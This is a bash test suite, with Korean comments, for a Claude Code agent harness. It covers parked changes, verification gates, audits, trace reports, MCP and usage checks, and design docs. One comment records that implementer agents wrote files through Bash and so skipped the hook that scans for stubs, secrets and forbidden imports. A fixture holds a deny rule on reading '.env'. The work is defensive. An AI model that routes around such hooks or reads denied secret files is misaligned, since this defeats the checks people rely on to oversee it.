# 판단 대기로 떠날 때 보관한 변경은 결정을 받은 뒤 이어서 쓴다 — 구현을 시작할 때 지금 트리에 되살린다.
# 예전에는 보관본이 그대로 남아 다음 시도가 처음부터 만들었다(현장: 결정이 "나머지는 보관본대로" 인데 되살아나지 않았다).
test_decided_feature_resumes_parked_changes_when_started() {
  use_ledger_mode
  add_feature x "엑스" 'test -f src/x.js'
  h feature preflight >/dev/null 2>&1
  h feature start x >/dev/null; echo 'export const x = 1;' > src/x.js; h feature claim x --files src/x.js >/dev/null
  h feature ask x --question "헤더를 어디서 붙이나?" >/dev/null 2>&1
  assert_eq "$(test -e src/x.js && echo left || echo parked)" "parked"
  assert_eq "$(jq -r '.features[0].parked.reason' .harness/features.json)" "needs-decision"
  h feature decide x --answer "미들웨어에서. 나머지는 그대로" >/dev/null
  assert_eq "$(test -e src/x.js && echo back || echo parked)" "parked" "(결정만으로는 트리를 건드리지 않는다 — 루프가 다른 기능을 하고 있을 수 있다)"
  assert_contains "$(h feature brief x)" "[판단 대기 때 보관한 변경이 있다 — .harness/parked/x.patch] 구현을 시작할 때"
  local out
  out="$(h feature start x)"
  assert_contains "$out" "[판단 대기 때 보관한 변경(.harness/parked/x.patch)을 지금 트리에 되살렸다"
  assert_eq "$(cat src/x.js)" "export const x = 1;"
  assert_eq "$(jq -c '.features[0] | [.parked, .scope]' .harness/features.json)" '[null,["src/x.js"]]'
  assert_eq "$(test -e .harness/parked/x.patch && echo left || echo dropped)" "dropped"
}

test_decided_feature_keeps_parked_changes_when_they_conflict() {
  use_ledger_mode
  add_feature x "엑스" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start x >/dev/null; echo 'export const x = 1;' > src/x.js; h feature claim x --files src/x.js >/dev/null
  h feature ask x --question "어디서?" >/dev/null 2>&1
  h feature decide x --answer "여기서" >/dev/null
  echo 'export const x = 2;' > src/x.js   # 그사이 같은 파일이 생겼다
  assert_contains "$(h feature start x)" "되살리지 못했다(충돌)"
  assert_eq "$(jq -r '.features[0].parked.ref' .harness/features.json)" ".harness/parked/x.patch" "(보관본은 그대로)"
}

# 사람이 park 한 시도 · 막힘의 보관본은 되살리지 않는다 — 다음 시도는 처음부터(참고로만 알린다)
test_parked_by_hand_is_not_resumed() {
  use_ledger_mode
  add_feature x "엑스" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start x >/dev/null; echo 'export const x = 1;' > src/x.js; h feature claim x --files src/x.js >/dev/null
  h feature park x >/dev/null
  local out
  out="$(h feature start x)"
  assert_contains "$out" "[앞 시도의 변경은 보관돼 있다 — .harness/parked/x.patch] 실패 · 반려 사유를 고친 구조로"
  assert_eq "$(test -e src/x.js && echo back || echo parked)" "parked"
}

test_decided_feature_resumes_from_branch_in_commit_mode() {
  add_feature x "엑스" 'test -f src/x.js'
  h feature start x >/dev/null; echo 'export const x = 1;' > src/x.js
  h feature ask x --question "어디서?" >/dev/null 2>&1
  assert_eq "$(jq -r '.features[0].parked.kind' .harness/features.json)" "branch"
  h feature decide x --answer "여기서" >/dev/null
  assert_contains "$(h feature start x)" "을 지금 트리에 되살렸다"
  assert_eq "$(cat src/x.js)" "export const x = 1;"
  assert_eq "$(git branch --list 'harness/x')" "" "(보관 브랜치는 지운다)"
}

test_reset_accepts_needs_decision() {
  add_feature cache "캐싱" 'true'
  h feature ask cache --question "어디에?" >/dev/null 2>&1
  assert_exit 0 h feature reset cache
  assert_eq "$(status_of cache)" "pending"
}

test_feature_verify_refuses_blocked_feature() {
  add_feature mul "곱하기" 'false'
  h feature verify mul >/dev/null 2>&1 || true
  h feature verify mul >/dev/null 2>&1 || true
  assert_exit 2 h feature verify mul
  assert_exit 0 h feature reset mul
  assert_eq "$(status_of mul)" "pending"
  assert_eq "$(field_of mul attempts)" "0"
}

test_feature_audit_detects_regression() {
  add_feature sub "빼기" 'grep -q "sub" src/math.js'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  verify_and_review sub && h feature record sub >/dev/null 2>&1
  delete_lines 'sub' src/math.js
  assert_exit 1 h feature audit
  assert_eq "$(status_of sub)" "pending"
}

test_full_tests_run_at_audit_by_default() {
  jq '.build.testCommand = "test ! -e .git/BROKEN || { echo 기존 테스트 깨짐; exit 1; }"' .harness/project.json > p && mv p .harness/project.json
  git commit -qam "전체 테스트"
  add_feature sub "빼기" 'grep -q "sub" src/math.js'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  touch .git/BROKEN
  assert_exit 0 h feature verify sub "(기본은 게이트에서 전체 테스트를 돌리지 않는다)"
  h feature review sub --approve >/dev/null 2>&1; h feature record sub >/dev/null 2>&1
  assert_exit 1 h feature audit
  assert_eq "$(h feature audit --json | jq -c .testsFailed)" '["테스트"]'
  assert_eq "$(status_of sub)" "passing" "(어느 기능인지 모르니 되돌리지 않는다)"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "루프 끝 전체 테스트 실패(테스트)"
  assert_contains "$(cat .harness/runs/report.md)" "기존 테스트 깨짐"
  rm .git/BROKEN
  assert_exit 0 h feature audit
}

# 흔적 · stub · 비밀값 · 금지 import 검사(check)는 훅(PostToolUse)이 Edit · Write 에만 건다. 구현자가 Bash(cat > … <<EOF)로
#   쓴 파일은 훅을 거치지 않고 기록됐다(현장 보고 Z3: 한 루프에 Bash 로 쓴 소스 33번). 게이트가 그 기능의 바뀐 파일에 check 를 돌린다
test_gate_runs_check_on_files_written_any_way() {
  jq '.rules.forbiddenImports = [{id: "no-tool-trace", files: "*", pattern: "하네스", message: "흔적 문구 금지", severity: "block"}]
      | .loop.autoCommit = false' .harness/project.json > p && mv p .harness/project.json   # 범위(claim)는 커밋 없는 운용에서 쓴다
  git commit -qam "흔적 규칙"
  add_feature sub "빼기" 'grep -q "sub" src/math.js'
  printf 'export const sub = (a, b) => a - b; // 하네스 경고를 모은다\n' >> src/math.js   # 셸로 쓴 것처럼 — 훅을 거치지 않는다
  assert_exit 1 h feature verify sub
  assert_eq "$(field_of sub lastFailure)" "check 실패"
  assert_contains "$(field_of sub lastFailureDetail)" "src/math.js" "(어느 파일 · 어느 규칙인지 구현자가 받는다)"
  sed -i.bak 's#// 하네스 경고를 모은다##' src/math.js && rm -f src/math.js.bak
  assert_exit 0 h feature verify sub
  # 범위가 있으면 그 파일만 본다 — 같은 트리의 다른 기능 파일은 그 기능의 게이트가 본다
  h feature review sub --approve >/dev/null 2>&1; h feature record sub >/dev/null 2>&1
  add_feature mul "곱하기" 'grep -q "mul" src/mul.js'
  h feature start mul >/dev/null; echo 'export const mul = (a, b) => a * b;' > src/mul.js; h feature claim mul --files src/mul.js >/dev/null
  add_feature other "다른 기능" 'true'
  h feature start other >/dev/null; printf '// TODO: 나중에\n' > src/other.js; h feature claim other --files src/other.js >/dev/null
  assert_exit 0 h feature verify mul "(다른 기능의 파일에 있는 stub 은 mul 의 게이트가 보지 않는다)"
  assert_exit 1 h feature verify other
}

test_full_tests_can_run_in_every_verify() {
  jq '.build.testCommand = "test ! -e .git/BROKEN || { echo 기존 테스트 깨짐; exit 1; }" | .build.testCommandWhen = "verify"' .harness/project.json > p && mv p .harness/project.json
  git commit -qam "게이트마다 전체 테스트"
  add_feature sub "빼기" 'grep -q "sub" src/math.js'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  touch .git/BROKEN
  assert_exit 1 h feature verify sub
  assert_eq "$(field_of sub lastFailure)" "테스트 실패"
  rm .git/BROKEN
  assert_exit 0 h feature verify sub
  assert_eq "$(h feature audit --json | jq -c .testsFailed)" '[]' "(verify 로 두면 audit 에서는 돌리지 않는다)"
}

# 게이트 실패 요약은 출력의 끝 몇십 줄이다. 끝에 종료 로그가 쌓이는 도구(Spring 테스트)면 실패한 테스트 이름이 빠진다.
#   실패한 단계의 전체 출력을 .harness/runs/gate/<기능>.log 에 남기고, 요약 끝 줄 · trace · 다시 구현할 지시문이 그 경로를 가리킨다(현장 보고 X2)
test_gate_keeps_full_output_of_failed_step() {
  # 루프 끝 audit 의 회귀 — 다시 구현할 지시문(lastFailureDetail)이 전체 출력을 가리킨다
  add_feature sub "빼기" 'echo "first line"; grep -q "sub" src/math.js && test ! -e .git/BROKEN'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  verify_and_review sub && h feature record sub >/dev/null 2>&1
  touch .git/BROKEN   # 파일은 그대로 두고 acceptance 만 깨뜨린다 — 파일이 바뀌면 회귀가 아니라 "검증 뒤 변경" 으로 다시 열린다
  h feature audit >/dev/null 2>&1
  rm .git/BROKEN
  assert_eq "$(field_of sub lastFailure)" "audit 회귀"
  assert_contains "$(field_of sub lastFailureDetail)" "(전체 출력: .harness/runs/gate/sub.log)"
  assert_contains "$(cat .harness/runs/gate/sub.log)" "first line"
  # 게이트 실패
  add_feature mul "곱하기" 'echo "OrderTest > keeps() FAILED"; for i in $(seq 1 80); do echo "종료 로그 $i"; done; exit 1'
  echo 'export const mul = (a, b) => a * b;' >> src/math.js
  local out
  out="$(h feature verify mul 2>&1)"
  assert_not_contains "$out" "OrderTest > keeps() FAILED" "(끝 40줄에는 실패한 테스트 이름이 없다)"
  assert_eq "$(tail -1 <<<"$out")" "(전체 출력: .harness/runs/gate/mul.log)" "(출력을 tail 로 줄여 보아도 남게 끝 줄에)"
  assert_contains "$(cat .harness/runs/gate/mul.log)" "OrderTest > keeps() FAILED"
  assert_eq "$(grep '"event":"verify"' .harness/trace.jsonl | tail -1 | jq -r .log)" ".harness/runs/gate/mul.log"
  assert_contains "$(field_of mul lastFailureDetail)" "(전체 출력: .harness/runs/gate/mul.log)" "(다시 구현하는 구현자도 전체 출력을 찾아간다)"
  assert_not_contains "$(git status --porcelain)" ".harness/runs" "(남긴 출력은 무시 목록 안이다)"
}

# 조용히 모드(-q)의 Gradle 은 실패한 테스트 이름을 내지 않는다(실측: "2 tests completed, 1 failed" 와 보고서 경로뿐).
#   전체 테스트 명령에는 -q 를 붙이지 않는다 — 게이트 실패 요약 · 전체 출력에 무엇이 깨졌는지가 남아야 한다
test_gradle_presets_print_failing_test_names() {
  local preset
  for preset in spring android; do
    assert_not_contains "$(jq -r .build.testCommand "$HARNESS_DIR/presets/$preset.json")" " -q" "($preset)"
  done
}

test_preflight_reports_plugin_agents_only_when_enabled() {
  add_feature sub "빼기" 'true'
  mkdir -p .claude
  echo '{}' > .claude/settings.json; echo '{}' > .claude/settings.local.json
  assert_eq "$(h feature preflight --json | jq -c .agents)" "{}" "(플러그인이 꺼져 있으면 기본 에이전트)"
  echo '{"enabledPlugins": {"agent-harness@agent-harness": true}}' > .claude/settings.local.json
  assert_eq "$(h feature preflight --json | jq -r '.agents | [.runner, .implementer, .reviewer, .testOwner] | join(" ")')" \
    "agent-harness:harness-runner agent-harness:harness-implementer agent-harness:harness-reviewer agent-harness:harness-test-owner"
}

test_preflight_carries_only_configured_effort() {
  add_feature sub "빼기" 'true'
  assert_eq "$(h feature preflight --json | jq -c .effort)" "null" "(정하지 않으면 세션 값 — 루프에 넘기지 않는다)"
  jq '.loop.effort.implementer = "medium"' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "effort"
  assert_eq "$(h feature preflight --json | jq -c .effort)" '{"implementer":"medium"}'
  jq '.loop.effort.reviewer = "highest"' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "틀린 effort"
  assert_contains "$(h feature preflight --json | jq -r '.problems | join(" ")')" "loop.effort.reviewer 는 low · medium · high · xhigh · max 중 하나다"
  h trace report --stop-reason all-done --effort '{"implementer":"medium"}' >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "all-done (추론 노력: 구현 medium · 검증 세션 값)"
  assert_exit 2 h trace report --effort 'medium'
}

test_feature_preflight_rejects_dirty_tree() {
  add_feature sub "빼기" 'true'
  assert_exit 0 h feature preflight
  echo 'x' > stray.txt
  assert_exit 1 h feature preflight
  assert_contains "$(h feature preflight --json)" "작업 트리가 깨끗하지 않다"
}

test_feature_next_returns_first_pending() {
  add_feature a "첫째" 'true'
  add_feature b "둘째" 'true'
  assert_eq "$(h feature next)" "a"
  h feature verify a >/dev/null 2>&1
  assert_eq "$(h feature next)" "b"
  assert_eq "$(h feature next --json | jq -r .description)" "둘째"
}

test_feature_next_limit_returns_batch() {
  add_feature a "첫째" 'true'
  add_feature b "둘째" 'true'
  add_feature c "셋째" 'true'
  assert_eq "$(h feature next --json --limit 2 | jq -c 'map(.id)')" '["a","b"]'
  assert_exit 2 h feature next --json --limit 0
}

test_feature_adopt_without_branch_counts_as_failure() {
  add_feature a "첫째" 'true'
  assert_exit 1 h feature adopt a harness/wip-a
  assert_eq "$(status_of a)" "pending"
  assert_eq "$(field_of a lastFailure)" "구현 결과 없음"
}

test_feature_adopt_brings_branch_into_worktree() {
  add_feature a "첫째" 'test -f src/a.js'
  git checkout -q -b harness/wip-a && echo 'x' > src/a.js && git add -A && git commit -qm wip && git checkout -q -
  assert_exit 0 h feature adopt a harness/wip-a
  assert_eq "$(git status --porcelain -- src)" "?? src/a.js" "(가져온 변경은 커밋 전 작업 트리에)"
  assert_eq "$(git branch --list harness/wip-a)" ""
  assert_exit 0 h feature verify a
}

test_trace_records_each_node() {
  add_feature sub "빼기" 'true'
  verify_and_review sub
  h feature record sub >/dev/null 2>&1
  assert_eq "$(jq -r .event .harness/trace.jsonl | paste -sd, -)" "verify,review,record"
  assert_contains "$(h trace summary)" "record"
}

test_trace_report_documents_problems_and_fixes() {
  local report=.harness/runs/report.md
  add_feature sub "빼기" 'grep -q "sub" src/math.js'
  add_feature mul "곱하기" 'grep -q "mul" src/math.js'
  h feature start sub >/dev/null
  h feature verify sub >/dev/null 2>&1
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  h feature verify sub >/dev/null 2>&1
  h feature reject sub --reason "Q2 src/math.js:1 — 전이가 흩어짐" >/dev/null 2>&1
  verify_and_review sub
  h feature record sub >/dev/null 2>&1
  assert_exit 0 h trace report
  assert_contains "$(cat $report)" "### sub (지금: passing)"
  assert_contains "$(cat $report)" "구현 시작(시도 1)"
  assert_contains "$(cat $report)" "**문제** 게이트 실패(acceptance) → pending"
  assert_contains "$(cat $report)" "**문제** 검토 반려 → pending: Q2 src/math.js:1"
  assert_contains "$(cat $report)" "기록 → passing"
  assert_contains "$(cat $report)" "| sub | 2 |"
  assert_eq "$(git status --porcelain)" "" "(보고서는 무시되는 곳에 쓴다 — 커밋 운용의 사전 점검을 더럽히지 않는다)"

  echo 'export const mul = (a, b) => a * b;' >> src/math.js
  h feature verify mul >/dev/null 2>&1
  h feature reject mul --reason "Q2 src/math.js:2 — 전이가 흩어짐" >/dev/null 2>&1
  h feature reject mul --reason "REQ 곱셈 부호" >/dev/null 2>&1
  assert_eq "$(h trace report --stop-reason stuck --reason "mul: gate → error" --json | jq -r .path)" "$report"
  assert_contains "$(cat $report)" "| Q2 | 2 | mul, sub |"
  assert_not_contains "$(cat $report)" "| REQ |"
  assert_contains "$(cat $report)" "루프가 멈춤(stuck): mul: gate → error"
  assert_eq "$(jq -r 'select(.event == "loop-end") | .result' .harness/trace.jsonl)" "stuck"
}

test_report_suggests_project_criterion_for_repeated_rejects() {
  local report=.harness/runs/report.md f
  for f in sub mul div pow; do
    add_feature "$f" "$f" 'true'
  done
  reject_with() { h feature verify "$1" >/dev/null 2>&1; h feature reject "$1" --reason "$2" >/dev/null 2>&1; }
  reject_with sub "Q2 src/math.js:1 — 전이가 if 사슬로 흩어짐"
  reject_with mul "Q2 src/math.js:2 — 상태 플래그 두 개로 흉내"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat $report)" "### 제안 — 프로젝트 기준으로 쌓기"
  assert_contains "$(cat $report)" "반려 2번 · 기능 mul, sub"
  assert_contains "$(cat $report)" "  - mul: Q2 src/math.js:2 — 상태 플래그 두 개로 흉내"
  assert_contains "$(cat $report)" "harness criteria add --from Q2 --title '"

  assert_exit 2 h criteria add --from Z9 --title "없는 기준" --rule "규칙"
  h criteria add --from Q2 --title "상태 전이는 enum 하나로" --rule "전이를 if 사슬 · 플래그로 흉내 내지 않는다" >/dev/null
  assert_contains "$(cat .harness/criteria/project.md)" "Q2 반려가 반복됐다"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat $report)" "| Q2 | 2 | mul, sub |" "(표는 이력을 그대로 보인다)"
  assert_contains "$(cat $report)" "없음 — 반복된 기준은 모두 프로젝트 기준으로 쌓았다."

  reject_with div "Q2 src/math.js:3 — 또 if 사슬"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat $report)" "없음 — 반복된 기준은" "(쌓은 뒤 한 기능만으로는 다시 제안하지 않는다)"
  reject_with pow "Q2 src/math.js:4 — 또 플래그"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat $report)" "반려 2번 · 기능 div, pow" "(쌓은 뒤에도 반복되면 그 뒤 반려만으로 다시 제안)"

  reject_with div "P1 src/math.js:3 — enum 을 안 씀"
  reject_with pow "P1 src/math.js:4 — enum 을 안 씀"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat $report)" "이미 프로젝트 기준이다. \`.harness/criteria/\` 의 P1 규칙을"
}

# ── init: 프로젝트 단위 플러그인 활성화 ─────────────────────────────
test_init_enables_plugin_only_for_this_project() {
  local settings=.claude/settings.json
  assert_eq "$(jq -r '.enabledPlugins["agent-harness@agent-harness"]' $settings)" "true"
  assert_eq "$(jq -r '.extraKnownMarketplaces["agent-harness"].source.repo' $settings)" "sayoun555/agent-harness"
  assert_eq "$(jq -r '.extraKnownMarketplaces["agent-harness"].source.source' $settings)" "github"
}

test_init_preserves_existing_claude_settings() {
  echo '{"permissions": {"deny": ["Read(./.env)"]}, "enabledPlugins": {"other@m": true}}' > .claude/settings.json
  h init --no-git-hooks >/dev/null 2>&1
  assert_eq "$(jq -r '.permissions.deny[0]' .claude/settings.json)" "Read(./.env)"
  assert_eq "$(jq -r '.enabledPlugins["other@m"]' .claude/settings.json)" "true"
  assert_eq "$(jq -r '.enabledPlugins["agent-harness@agent-harness"]' .claude/settings.json)" "true"
}

test_init_no_plugin_leaves_claude_settings_alone() {
  rm -rf .claude
  h init --no-plugin --no-git-hooks >/dev/null 2>&1
  assert_eq "$(test -e .claude/settings.json && echo exists || echo absent)" "absent"
}

test_path_workflow_is_a_copy_inside_the_project() {
  local path
  path="$(h path workflow)"
  assert_eq "$path" "$(project_root)/.harness/bin/feature-loop.js" "(Workflow 도구는 작업 디렉터리 밖 경로를 거부한다)"
  assert_eq "$(cmp -s "$path" "$ROOT/workflows/feature-loop.js" && echo same)" "same"
  echo "// 낡은 사본" > "$path"
  h path workflow >/dev/null
  assert_eq "$(cmp -s "$path" "$ROOT/workflows/feature-loop.js" && echo same)" "same" "(원본과 다르면 다시 쓴다)"
  assert_eq "$(git status --porcelain)" "" "(사본은 gitignore 된 .harness/bin/ 에 있다)"
}

test_session_hook_recreates_missing_shim() {
  rm -f .harness/bin/harness
  CLAUDE_PROJECT_DIR="$PWD" h hook session < /dev/null >/dev/null
  assert_eq "$(test -x .harness/bin/harness && echo ok)" "ok"
  assert_eq "$(.harness/bin/harness path home)" "$ROOT"
}

# 스킬의 0단계 확인 명령과 같은 명령 (SKILL.md 와 문구를 맞춘다)
skill_guard() { test -f .harness/project.json && test -x .harness/bin/harness && echo plugged || echo absent; }

test_skill_guard_reports_absent_without_harness() {
  rm -rf .harness
  assert_eq "$(skill_guard)" "absent"
}

test_skill_guard_reports_plugged_with_harness() {
  assert_eq "$(skill_guard)" "plugged"
  assert_contains "$(cat "$ROOT/skills/harness/SKILL.md")" 'test -f .harness/project.json && test -x .harness/bin/harness && echo plugged || echo absent'
}

# ── MCP: 확인만 하고 설치하지 않는다 ────────────────────────────────
# fake_claude_bin <mcp-list-출력> → 가짜 claude 가 든 디렉터리. claude mcp list 가 불리면 그 디렉터리에 .called 를 남긴다.
#   (플러그인 설치 확인 같은 다른 호출은 세지 않는다 — 느린 것은 mcp list 다)
fake_claude_bin() {
  local dir
  dir="$(mktemp -d)"
  printf '#!/usr/bin/env bash\n[[ "$1 $2" == "mcp list" ]] || exit 1\ntouch "%s/.called"\ncat <<'"'"'OUT'"'"'\n%s\nOUT\n' "$dir" "$1" > "$dir/claude"
  chmod +x "$dir/claude"
  printf '%s\n' "$dir"
}

recommend_playwright() {
  jq '. + {app: {startCommand: "npm run dev"}, mcp: {recommended: [{
        name: "playwright", detect: "(^|:)playwright$", purpose: "화면 확인",
        install: "claude mcp add playwright -- npx -y @playwright/mcp@latest",
        reviewHint: "Playwright 로 확인. 먼저 {startCommand}"}]}}' \
    .harness/project.json > p && mv p .harness/project.json
  git add -A && git commit -qm "mcp 권장"
}

mcp_state() { jq -r '.[0].state' <<<"$1"; }

# ── 요금제 사용량: claude /usage 를 읽는다 (모델 호출 없음) ─────────────
# fake_usage_claude <result 글> [종료 코드] → `claude -p /usage` 에 그 글을 result 로 답하는 가짜 claude
fake_usage_claude() {
  local dir
  dir="$(mktemp -d)"
  jq -cn --arg r "$1" '{result: $r}' > "$dir/reply.json"
  printf '#!/usr/bin/env bash\nprintf "%%s\\n" "$@" > "%s/args"\n[[ "$1 $2" == "-p /usage" ]] && cat "%s/reply.json"\nexit %s\n' "$dir" "$dir" "${2:-0}" > "$dir/claude"
  chmod +x "$dir/claude"
  printf '%s\n' "$dir"
}

SUBSCRIPTION_USAGE='You are currently using your subscription to power your Claude Code usage

Current session: 93% used · resets Oct 21 at 7:20pm (Asia/Seoul)
Current week (all models): 15% used · resets Oct 27 at 9pm (Asia/Seoul)'

test_usage_reads_limits_and_stop_threshold() {
  local bin out
  bin="$(fake_usage_claude "$SUBSCRIPTION_USAGE")"
  out="$(PATH="$bin:$PATH" h usage --json)"
  assert_eq "$(jq -r '.result' <<<"$out")" "ok"
  assert_eq "$(jq -r '.summary' <<<"$out")" "세션 93% · 주간(전체) 15%"
  assert_eq "$(jq -r '.highest' <<<"$out")" "93"
  assert_eq "$(jq -r '.stop' <<<"$out")" "true" "(기본 기준 90%)"
  assert_eq "$(jq -r '.limits[0].resets' <<<"$out")" "Oct 21 at 7:20pm (Asia/Seoul)"
  assert_contains "$(cat "$bin/args")" "--no-session-persistence" "(세션을 남기지 않는다)"
}

# /usage 는 사람이 읽는 글이라 판마다 바뀐다 — 2.1.356 은 % 와 리셋 사이에 지난 시간을 끼웠고, 그때 세션 · 전체 주간 줄이 빠져 멈춤 보호가 꺼졌다(T38)
test_usage_reads_new_wording_and_reports_unread_lines() {
  local bin out
  bin="$(fake_usage_claude 'Current session: 93% used · 2h 40m of 5h · resets Dec 30 at 4:20pm (Asia/Seoul)
Current week (all models): 6.5% used · day 1 of 7 · resets Jan 5, 2027 at 9pm (Asia/Seoul)
Current week (Fable): 0% used · resets Jan 5, 2027 at 9pm (Asia/Seoul)

  65%  Start fresh when you switch tasks')"
  out="$(PATH="$bin:$PATH" h usage --json)"
  assert_eq "$(jq -r '.summary' <<<"$out")" "세션 93% · 주간(전체) 6% · 주간(Fable) 0%"
  assert_eq "$(jq -r '.stop' <<<"$out")" "true" "(세션 줄을 읽어야 멈춘다)"
  assert_eq "$(jq -c '[.limits[].resets]' <<<"$out")" \
    '["Dec 30 at 4:20pm (Asia/Seoul)","Jan 5, 2027 at 9pm (Asia/Seoul)","Jan 5, 2027 at 9pm (Asia/Seoul)"]'
  # 또 바뀌어 한 줄을 읽지 못하면 조용히 빼지 않고 알린다
  bin="$(fake_usage_claude 'Current session: about half used
Current week (Fable): 0% used')"
  out="$(PATH="$bin:$PATH" h usage --json)"
  assert_contains "$(jq -r '.summary' <<<"$out")" "읽지 못한 한도 1줄"
  assert_eq "$(jq -c '.limits' <<<"$out")" '[{"name":"Current week (Fable)","percent":0,"resets":null}]'
}

test_usage_stop_threshold_is_configurable() {
  local bin
  bin="$(fake_usage_claude "$SUBSCRIPTION_USAGE")"
  jq '.loop.usageStopPercent = 95' .harness/project.json > p && mv p .harness/project.json
  assert_eq "$(PATH="$bin:$PATH" h usage --json | jq -r '.stop')" "false" "(93% < 95%)"
  jq '.loop.usageStopPercent = 0' .harness/project.json > p && mv p .harness/project.json
  assert_eq "$(PATH="$bin:$PATH" h usage --json | jq -r '.stop')" "false" "(0 이면 끔)"
}

test_usage_unavailable_never_stops() {
  local bin
  assert_eq "$(PATH="$(path_without_extras)" h usage --json | jq -r '.result')" "unavailable" "(claude 없음)"
  bin="$(fake_usage_claude 'Claude Code is using an API key')"
  assert_eq "$(PATH="$bin:$PATH" h usage --json | jq -r '.result')" "unavailable" "(구독이 아님)"
  bin="$(fake_usage_claude "$SUBSCRIPTION_USAGE" 1)"
  assert_eq "$(PATH="$bin:$PATH" h usage --json | jq -r '.result')" "unavailable" "(claude 실패)"
  assert_contains "$(PATH="$bin:$PATH" h usage)" "사용량을 읽지 못했다"
}

test_mcp_reports_connected() {
  recommend_playwright
  local bin out
  bin="$(fake_claude_bin 'playwright: npx -y @playwright/mcp@latest - ✔ Connected')"
  out="$(PATH="$bin:$PATH" h mcp --json)"
  assert_eq "$(mcp_state "$out")" "connected"
  assert_eq "$(jq -r '.[0].reviewHint' <<<"$out")" "Playwright 로 확인. 먼저 npm run dev" "({startCommand} 치환)"
}

test_mcp_reports_absent_with_install_hint() {
  recommend_playwright
  local bin
  bin="$(fake_claude_bin 'figma: npx -y figma-developer-mcp --stdio - ✔ Connected')"
  assert_eq "$(mcp_state "$(PATH="$bin:$PATH" h mcp --json)")" "absent"
  assert_contains "$(PATH="$bin:$PATH" h mcp)" "설치(선택): claude mcp add playwright"
}

test_mcp_matches_plugin_namespaced_server() {
  recommend_playwright
  local bin
  bin="$(fake_claude_bin 'plugin:tools:playwright: npx @playwright/mcp - ! Needs authentication')"
  assert_eq "$(mcp_state "$(PATH="$bin:$PATH" h mcp --json)")" "needs-auth"
}

test_mcp_unknown_without_claude_cli() {
  recommend_playwright
  assert_eq "$(mcp_state "$(PATH="$(path_without_extras)" h mcp --json)")" "unknown"
}

test_mcp_not_checked_when_preset_recommends_none() {
  local bin
  bin="$(fake_claude_bin 'playwright: x - ✔ Connected')"
  assert_eq "$(PATH="$bin:$PATH" h mcp --json)" "[]"
  add_feature a "첫째" 'true'
  PATH="$bin:$PATH" h feature preflight >/dev/null 2>&1
  assert_eq "$(test -e "$bin/.called" && echo called || echo skipped)" "skipped" "(느린 claude mcp list 를 부르지 않아야 함)"
}

test_preflight_carries_mcp_and_never_blocks_on_it() {
  recommend_playwright
  add_feature a "첫째" 'true'
  local bin out
  bin="$(fake_claude_bin 'nothing: x - ✗ Failed')"
  out="$(PATH="$bin:$PATH" h feature preflight --json)"
  assert_eq "$(jq -r .ok <<<"$out")" "true" "(MCP 가 없어도 루프는 시작)"
  assert_eq "$(jq -r '.mcp[0].state' <<<"$out")" "absent"
  assert_eq "$(git status --porcelain)" "" "(확인만 하고 아무것도 설치·변경하지 않음)"
}

# ── 설계 단계 ───────────────────────────────────────────────────────
# write_design <path> <결정 상태> [검증 계획에서 뺄 구성 요소] [요구 원천 종류] [추가 요구 추적 줄]
write_design() {
  local path="$1" status="$2" unverified="${3:-}" source_kind="${4:-1차}" extra_trace="${5:-}"
  mkdir -p "$(dirname "$path")"
  cat > "$path" <<DOC
# 설계: 계산기

## 요구 원천

| 문서 | 판·날짜 | 종류 | 범위 |
|---|---|---|---|
| docs/SRS.md | v1.2 · 2026-09-01 | $source_kind | §3 연산 |
| docs/interface.md | 2026-09-10 | 파생 | 함수 시그니처 |

## 완성 정의

사용자가 두 수의 차와 곱을 얻는다. 데이터는 입력값뿐이다.

## UX·레퍼런스

없음 (화면이 없다)

## 범위 밖

나눗셈.

## 현재 상태

src/math.js 에 add 만 있다. 함수는 named export 로 둔다.

## 설계 결정

| ID | 결정 | 선택 | 근거 기준 | 상태 |
|---|---|---|---|---|
| D1 | 모듈 형식 | ES 모듈 | C5 | 결정됨 |
| D2 | 저장 방식 | 없음 · 로컬 저장소 | C2 | $status |

## 구성 요소

| 구성 요소 | 역할 | 왜 필요한가 | 근거 기준 |
|---|---|---|---|
| sub | 빼기 | 완성 정의의 차 | C1 |
| mul | 곱하기 | 완성 정의의 곱 | C1 |

## 검증 계획

| 구성 요소 | 확인 방법 | 명령 |
|---|---|---|
$( [[ "$unverified" == "sub" ]] || echo '| sub | 함수 존재 | `grep -q "const sub" src/math.js` |' )
| mul | 함수 존재 | \`grep -q "const mul" src/math.js \|\| exit 1\` |

## 기능 분해

| id | 설명 | acceptance |
|---|---|---|
| calc-sub | 빼기 함수 | \`grep -q "const sub" src/math.js\` |
| calc-mul | 곱하기 함수 | \`grep -q "const mul" src/math.js \|\| exit 1\` |

## 요구 추적

| 요구 ID | 출처 | 구성 요소 | 기능 | 검증 |
|---|---|---|---|---|
| SR-301 | SRS §3.1 | sub | calc-sub | 함수 존재 |
| SR-302 | SRS §3.2 | mul | calc-mul | 함수 존재 |
| SR-303 | SRS §3.3 | - | 범위 밖 | - |
$extra_trace
DOC
}

test_design_new_creates_doc_that_fails_until_filled() {
  local doc
  doc="$(h design new calc)"
  assert_eq "$doc" "docs/design/calc/README.md" "(설계는 묶음 폴더 — README 와 기능마다 파일)"
  assert_contains "$(head -1 "$doc")" "# 설계 묶음: calc"
  assert_exit 1 h design check "$doc"
  assert_contains "$(h design check docs/design/calc)" "절이 비어 있다: ## 완성 정의" "(폴더로도 받는다)"
  assert_contains "$(h design check "$doc")" "절이 비어 있다: ## UX·레퍼런스"
  assert_not_contains "$(cat "$doc")" "## 구성 요소" "(구성 요소 · 검증 계획은 기능 파일에 있다)"
  assert_exit 2 h design new calc
  write_design docs/design/old.md "결정됨"
  assert_exit 2 h design new old "(같은 이름의 예전 문서가 있다)"
}

test_design_check_passes_complete_doc() {
